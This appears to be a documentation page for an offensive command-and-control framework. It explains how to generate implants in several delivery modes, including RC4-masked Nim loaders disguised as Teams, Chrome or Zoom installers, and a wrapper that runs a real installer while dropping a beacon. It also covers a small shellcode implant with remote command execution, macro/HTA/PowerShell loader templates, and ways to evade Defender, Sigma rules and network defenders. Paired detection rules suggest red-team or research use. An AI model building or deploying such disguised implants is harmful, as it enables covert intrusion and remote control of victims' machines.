# Deployment Modes

`kitgen generate --mode <stageless|staged|nim-loader|shellcode>` emits different delivery artifacts that all converge on the same fully functional rascal joining the mesh; only the delivery differs.

```mermaid
graph TD
    gen["kitgen generate --mode <x>"]
    gen --> stageless["Stageless: full rascal binary (~33 MB)"]
    gen --> staged["Staged: Go stub + payload.enc + staging-key.enc (~12 MB stub)"]
    gen --> nim["Nim-loader: rd_loader.exe (RC4-masked, disguised)"]
    gen --> shellcode["Shellcode: stub.bin (PIC C) + payload.enc (~2-4 KB)"]

    stageless --> mesh["Same rascal joins the mesh"]
    staged -->|"fetches + decrypts at runtime"| mesh
    nim -->|"decodes + runs the embedded rascal"| mesh
    shellcode -.->|"loader stages — rest-gap"| mesh
```

| Mode | Artifacts | Size | On-disk footprint | Status |
|---|---|---|---|---|
| **1 · Stageless** | full `rascal` | **~33 MB** (linux/amd64, `-s -w -trimpath`) | binary (or ghosting) | Done — default |
| **2 · Staged** | Go `stub` + `payload.enc` + `staging-key.enc` | **~12 MB** stub | stub only (self-deletes); rascal never in cleartext on disk (Linux memfd) | Done (`cmd/stub`) |
| **Nim-loader** | native Nim `rd_loader.exe` (payload embedded, or with disguised sidecar) | **~37 MB** embedded / **~130 KB** loader + sidecar | loader PE; recovered rascal briefly written to temp (P4) | Done — **windows/amd64 only**; build host needs `nim` and `mingw-w64` |
| **3 · Shellcode** | `stub.bin` (PIC C) + `payload.enc` | ~2–4 KB (target) | none (in-memory, intended) | **Rest-gap** — resolver runtime-verified, loader stages TODO |

**Nim-loader** wraps a stageless rascal in a small native loader with no Go-runtime fingerprint: the rascal is built, RC4-masked and disguise-wrapped by `pkg/loaderpack`, then cross-compiled into a Windows PE via mingw, in one command. Options:

- `--loader-disguise` — teams/onedrive/chrome/edge/slack/zoom/adobe/java/sevenzip/firewall/vpn/ipv4/json; the last five mimic installer/updater binaries and pair with wrapper mode.
- `--loader-key` — RC4 key.
- `--loader-sidecar` — sidecar instead of embedded payload.
- `--loader-proc-name` / `--loader-data-name` — override the dropped-image name and on-disk blob filename; the encoding is baked, so a renamed blob still decodes.
- `--rascal-drop-dir` — drop the rascal outside `%TEMP%`.

RC4 here is obfuscation, not confidentiality: the key ships in the loader. See [`loader/nim/README.md`](../../loader/nim/README.md).

### Installer wrapper (`--installer-mode wrap`, blueprint C1)

With `--installer-mode wrap --installer-binary <path>`, nim-loader embeds the operator's own installer, RC4-masked, alongside the rascal. On target the loader launches the real installer (visible, foreground) and drops and starts the rascal. The rascal is forced embedded (`--loader-sidecar` is ignored); `--installer-name` sets the dropped installer's filename (default: the binary's basename). Name the output like the installer (`--out TeamsSetup.exe`).

Wrap-mode options:

- `--installer-args "<str>"` — installer arguments, e.g. `"/S /quiet /norestart"`.
- `--installer-hidden` — hidden installer window (pair with silent args).
- `--installer-drop-dir <dir>` — drop and run the installer outside the Windows temp directory.
- `--installer-wait` — block until the installer exits.
- Start order defaults to installer first; `--rascal-first` inverts it.
- `--rascal-delay <dur>` — Go duration (e.g. `3s`) before starting the rascal.
- `--rascal-gate` — start the rascal only if the installer exits 0. It reads the exit code, so it implies `--installer-wait`, forces installer-first order and is incompatible with `--rascal-first`; a failed cover install leaves no beacon.

The framework never ships or downloads a third-party installer; the operator supplies an authorized copy via `--installer-binary`. **Rest-gap:** the wrapper is not code-signed (no Authenticode), so SmartScreen/Gatekeeper still flag it; signing is the operator's responsibility. Blueprint follow-ups C2 (DLL side-load) and C3 (MSI transform) remain open.

## Size note

A Go binary cannot reach KB scale: the runtime plus uTLS/http2/crypto stack has a floor in the low double-digit MB. The measured Mode-2 stub is **~12 MB**; the earlier "~50–100 KB" figure was retracted. The "~2–4 KB" figure applies only to the Mode-3 C/ASM PIC stub.

## Staged trade-off

Staged does not reduce total bytes (~12 MB stub + ~33 MB payload > ~33 MB stageless). Its value is qualitative:

- The rascal never lands in cleartext on disk (Linux memfd).
- Smaller initial-access footprint.
- The large fetch goes to a legitimate-looking cloud API rather than operator infrastructure.
- The payload is encrypted and one-time: the key is deleted after fetch, so the residual blob is worthless.

For byte thrift, use stageless. See [Staging and Crypto](Staging-and-Crypto.md).

## Mode 3 (shellcode) — verified vs TODO

| Component | Status |
|---|---|
| `peb_base` (`GS:[0x60]`) | implemented — **runtime-verified** (Win11 ARM64 x64-emu) |
| `find_module` (PEB LDR walk, ror13) | implemented — **runtime** (bases == `GetModuleHandle`) |
| `find_export` (export dir, ror13, forward-guard) | implemented — **runtime** (6 exports == `GetProcAddress`) |
| `find_config` (marker scan), `stub_entry` orchestration | implemented — **compile-only** |
| `fetch_https` (WinHTTP) | **TODO scaffold — returns `-1`** |
| `aes256_gcm_open` | **TODO scaffold — returns `-1`** |
| `exec_payload` (in-memory PE map) | **TODO scaffold — returns `-1`** |
| PIC-blob injection / full loader runtime | **UNVERIFIED** |

The three loader stages return `-1` rather than faking success; `stub_entry` resolves KERNEL32 then bails at the first `fetch_https`. `build.sh` Stage 2 (flat `.bin`) exits 3 if `objcopy` is missing rather than emit a fake artifact, and `kitgen generate --mode shellcode` aborts with a pointer to the README. The PIC stub would use OS schannel (WinHTTP), a different fingerprint from the Mode-2 uTLS Chrome ClientHello.

Detection pairing: `detection/yara/mode3_pic_stub.yar` (low confidence — validated against a dev-compiled, unpatched `stub.bin`).

## Bandit

Bandit is a separate implant type (`bandit-src/`, `pkg/bandit`, `kitgen bandit`), not a fourth delivery mode: ~13 KB of position-independent code, no libp2p, no mesh. The mesh begins at its handler.

| | Bandit | Mode-3 stub |
|---|---|---|
| blob | **13 380 B** (windows/x64) / **13 008 B** (linux/x64) / **13 248 B** (linux/arm64) | 645 B (see below) |
| entry at offset 0 | **yes**, asserted by the build | **no** — `stub_entry` was at `+0x21b` |
| `.rdata` preserved | **yes** (one merged section) | **no** — `--only-section=.text` drops it |
| taskable | **yes** — beacon loop, `exec`, modules | no — one-shot fetch-and-detonate |
| authority | **SHA-256 hash chain**: a PSK leak is not RCE | PSK-derived key only |
| crypto | ChaCha20-Poly1305 + SHA-256, hand-written, **KAT-verified** | AES-GCM — `return -1` |
| transports | HTTP **and** a local plane (named pipe / AF_UNIX) | WinHTTP — `return -1` |
| executed on a target | **yes** — windows/x64 and linux/arm64 | no |

Bandit does not replace Mode 3's goal of landing a full rascal from a tiny buffer; that is its `BOP_STAGEUP` opcode, which currently answers *not implemented*. It provides a taskable beachhead with an authority model the other non-mesh planes lack.

### Why a mini-implant

A rascal is 31–38 MB: the right artifact once a foothold is worth keeping, the wrong one for the first thirty seconds of an intrusion, for a host that may be lost, or for an RCE with a small buffer.

### Authority — the hash chain

`pkg/polling`, `pkg/lots` and `pkg/teamsc2` execute any command that decrypts under a PSK-derived key, so a PSK leak is RCE on those planes. Bandit does not inherit that property.

```
s     = 32 random bytes, operator-side only
T[0]  = s,  T[i+1] = SHA256(T[i])
baked = T[N]                          <- into the implant
task k reveals T[N-k]
```

A task is accepted only if `SHA256^j(token) == head` for `j` in `1..64`, then `head = token`. A PSK/reg_key leak lets an attacker read results and impersonate the agent to the handler, but not task the host; a captured implant holds a spent head, and forging the next token needs a preimage. Cost is ~0 bytes, where Ed25519 would add 4–6 KB (CNG has no Ed25519 to borrow). Price: tasks are ordered, finite and single-writer, and at most **63 consecutive lost tasks** are tolerated.

### Transport planes

`kitgen bandit transports [windows|linux]` prints this with per-OS detail.

| Plane | Buys | Needs | Avoid if |
|---|---|---|---|
| **local** (named pipe / AF_UNIX) | quiet — no network egress; ordinary local IPC | a handler process on the same host | nothing is listening there yet; this plane does not bootstrap itself |
| **http** | reach — works with nothing else deployed | a listener speaking the Bandit wire contract | the operator console is the listener (an inbound internet listener on operator infrastructure) |

Recommended order: (1) local, handled by a rascal on the host; (2) http to a handler rascal in the same network; (3) http to an operator-controlled redirector; (4) http straight to the console, lab only.

Both planes are compiled in; the config picks the primary and `--fallback` allows the other as a retry.

### Status

The windows/x64 and linux/arm64 blobs have run end-to-end on real hosts: mapped RW→`PAGE_EXECUTE_READ` (never RWX) and called at offset 0 from an arbitrary address with no relocation, ~60 beacons over WinHTTP, `exec` through `cmd.exe` with output returned, retasking, and a clean scrubbing exit. The authority gate was proven in both negative directions: forged and spent tokens were each dropped silently, and the next legitimate task still landed.

All three planes are driven: HTTP, the AF_UNIX plane with zero TCP sockets measured on the live implant process, and the Windows named pipe with the complete authority matrix. Not covered:

- **linux/x64 was never executed** (only arm64; syscall numbers, trap instruction and clone/dup3 argument order are per-architecture).
- Delivery was a standalone runner, so none of `loader/sc`'s injection techniques is tested.
- It is not a Defender bypass claim: real-time protection was on with no detection, but the host had 0 ASR rules, no network protection and no MDE/EDR onboarding.
- The COFF/BOF loader module and stage-up module are not written (`BOP_STAGEUP` answered `not implemented`).

In detection terms, Sysmon recorded the run correctly but the paired Sigma rule did not fire, because it keys on a LOLBin parent and the parent was an unknown binary in `%TEMP%`; a third rule covers the measured case. Once Bandit is injected rather than run standalone, the parent is a legitimate signed process and no `process_creation` rule sees it; that needs EDR or ETW-TI telemetry.

`kitgen bandit gaps` prints the full ledger. The Linux HTTP plane is plaintext and takes a literal IPv4 only (no TLS client or DNS resolver fits the budget), and the domain-join gate cannot be answered on Linux; both are refused at generation time.

### Generating

```bash
cd bandit-src && ./build.sh all          # needs zig + mingw-w64 on the build host

export MESH_PSK='…'                       # outbound key derived from it, never on argv
kitgen bandit transports
kitgen bandit generate --os windows --transport http \
    --host cdn.example.com --port 443 --path /api/v1/sync \
    --jitter 35 --gate-debugged --out bandit.bin
kitgen bandit inspect --in bandit.bin
kitgen bandit gaps
```

Output formats: `raw hex b64 c ps1 cs vba nim rs escape`; the `nim` form feeds `loader/sc/build.sh --embed`, which carries seven injection techniques and environmental-keying gates. `generate` prints the chain seed once and writes it nowhere; without it the implant can never be tasked.

Detection pairing: `detection/yara/bandit_pic_implant.yar` (validated HIT/MISS per target) plus `detection/sigma/bandit_implant_beacon.yml` (behavioural; Bandit carries no fixed marker). Source of truth: [`bandit-src/README.md`](../../bandit-src/README.md).

## Loader templates

`stub-src/templates/{macro.vba,hta.html,ps1.ps1}` are initial-access loader scaffolds for the stub.

## Ratatoskr overlay transport — provisioning order

Ratatoskr (`-transport ovl` / `ovl+tcp`) requires a reachable peering hub before kits are deployed. The hub identity must exist first, because a kit's peering pins the hub's ed25519 public key with `?key=`.

```
# 1. Generate the hub identity and peering URI (-o, --host, --listen; no --out)
kitgen ovl-identity -o hub-identity.key --host hub.example.com
#    Prints three lines: identity path, hex public key, and the pinned peering URI:
#      tls://hub.example.com:443?key=<64-hex>
#    No password is taken or printed; the link password is derived from the PSK
#    inside the agent, and ?password=/userinfo in --listen are rejected.
#    --listen defaults to tls://0.0.0.0:443; a wildcard listen needs --host, and
#    a --host NAME must be publicly resolvable (the agent resolves over DoH only,
#    with no local-resolver fallback).
#    Keep hub-identity.key secret; the peering URI is the only artefact to share.

# 2. Start the hub (ratatoskr-hub = transport ovl+tcp, listener tls://0.0.0.0:443;
#    needs a kit built with -tags meshalt / --transport ovl or rly)
rascal -profile ratatoskr-hub -identity hub-identity.key -psk "$MESH_PSK"

# 3. Seal the hub/peer bootstrap address(es) into a dead drop via the controller
#    REPL (with MESH_PSK exported), then publish the blob:
#      deaddrop-encode 24h <multiaddr> [multiaddr…]
#    It prints the base64 blob plus a LoTS placement snippet. The payload is
#    encrypted with keyderiv.Key32(psk, "deaddrop"), so publishing it openly
#    reveals nothing without the PSK. On an overlay-only agent the addresses must
#    be overlay multiaddrs; a target kit never bakes one — -ovl-peer is for lab
#    and hub-to-hub links only.

# 4. Build the agent kit. No peering and no dead-drop URL are baked:
kitgen generate --profile ratatoskr …
#    (--ratatoskr is shorthand for --transport ovl --profile ratatoskr.)
#    At launch the rascal takes its dead-drop channel as a RUNTIME flag:
#    -deaddrop-http <url>, -deaddrop-doh-txt, -deaddrop-gist, -deaddrop-lots,
#    -deaddrop-chain, -deaddrop-image or -deaddrop-static <blob>.
#    There is no kitgen --deaddrop-http flag.
```

Kits find the hub at first run through the dead-drop cascade. If the hub moves, publish a fresh drop; running agents re-fetch it on the next `StartResilient` cycle.

### When this is the wrong answer

An overlay transport introduces a long-lived peering to an operator-controlled hub, a different exposure profile from a TCP rascal dialling sibling peers:

- A defender correlating a persistent TLS connection to one external IP on port 443 can identify the hub without decrypting anything.
- The agent's ClientHello is Go-shaped, and `-tls-mimic` is refused in overlay mode. The `ws://` plus reverse-proxy posture moves TLS off the rascal but not the peering pattern.
- Losing the hub breaks mesh reach for `ovl`-only nodes; `ovl+tcp` bridge nodes retain TCP reach.

Use Ratatoskr when the engagement needs NAT traversal without relay reservations, the operator cannot deploy reachable bootstrap IPs for every target, or address stability is operationally necessary. Prefer classic TCP/WS with mDNS/DHT when attribution of a persistent hub connection is the higher risk, the deployment is short-lived, or targets can reach operator infrastructure directly.

## Gjallarhorn relay transport — how the capability reaches a host

The relay transport (`-transport rly` / `rly+tcp`, `relayalt` build tag) is not a delivery mode but another way to reach the mesh. The transport set is fixed at `libp2p.New`, so an agent that came up on `tcp` can never open a relay tunnel later. There are two routes, and the second is the default:

1. **Baked, by name.** `kitgen generate --transport rly+tcp --profile gjallarhorn-hub` for the operator-side endpoint, or `--transport rly --profile gjallarhorn-burst` for an agent. `rly`/`rly+tcp` always add `-tags relayalt`. No other preset carries this transport, and a test iterates every builtin to keep it that way.
2. **Delivered, as a sibling process.** `rly deliver` starts a second rascal (`-tags relayalt --transport rly+tcp --capset sleeper`) as a direct child of the running implant; the two meet on the local mesh over loopback. This is the default because baking the relay into every kit would put the relay hostname and its two API paths into the string table of artifacts that never use them. See [Command Reference ▸ `rly`](Command-Reference.md) for the three costs.

### When a relay transport is the wrong answer

A relay transport removes the attributable operator endpoint that Ratatoskr's hub has: the relayed address is allocated by Microsoft, so there is no operator IP to correlate a persistent connection against. It is narrower than it sounds — the agent still holds a sustained TLS session to a named destination in a vendor's detection content.

- **Published, signatured technique.** Documented on 2026-06-16 by a commercial endpoint vendor as the channel of a Go backdoor in a ransomware intrusion: anonymous visitor token, the conferencing provider's relay for setup, then a QUIC session to C2. Choosing it means choosing a technique already in vendor detection content. Vendor coverage for Yggdrasil-overlay C2 or `ws` + `-tls-mimic` has not been measured here.
- **The premise is unverified.** The destination is chosen because enterprises are said to exempt it from TLS inspection, but the measurement network had no TLS-inspecting proxy in the path.
- **`-tls-mimic` is refused**, as in overlay mode.
- **`persistent` is a continuously held allocation.** A host holding a session to a conferencing relay while sitting in no meeting is anomalous, which is why `-work-hours` gates it continuously and `burst` is the posture for a target host.
- **The delivered route's loudest artefact is local:** a direct child of the implant with a loopback `-bootstrap` and a sustained TLS session to a conferencing relay, readable from process and socket telemetry without inspecting relay traffic.
- **It cannot bootstrap a dead host.** `-rly-signal site`/`poll` make it nearly bootstrap-capable, but a host whose last channel is dead cannot be resurrected.

Use it when the engagement needs egress that resembles conferencing traffic to a destination the target permits, and the operator accepts the published signatures; the best case is the `burst` posture with an operator-controlled `gjallarhorn-hub`. Prefer Ratatoskr or `ws`/`--tls-mimic` when egress inspection is unknown, the engagement is long-lived, or existing detection content is the higher risk.

Full detail: [Transport and Networking ▸ Gjallarhorn](Transport-and-Networking.md#gjallarhorn-relay-transport).
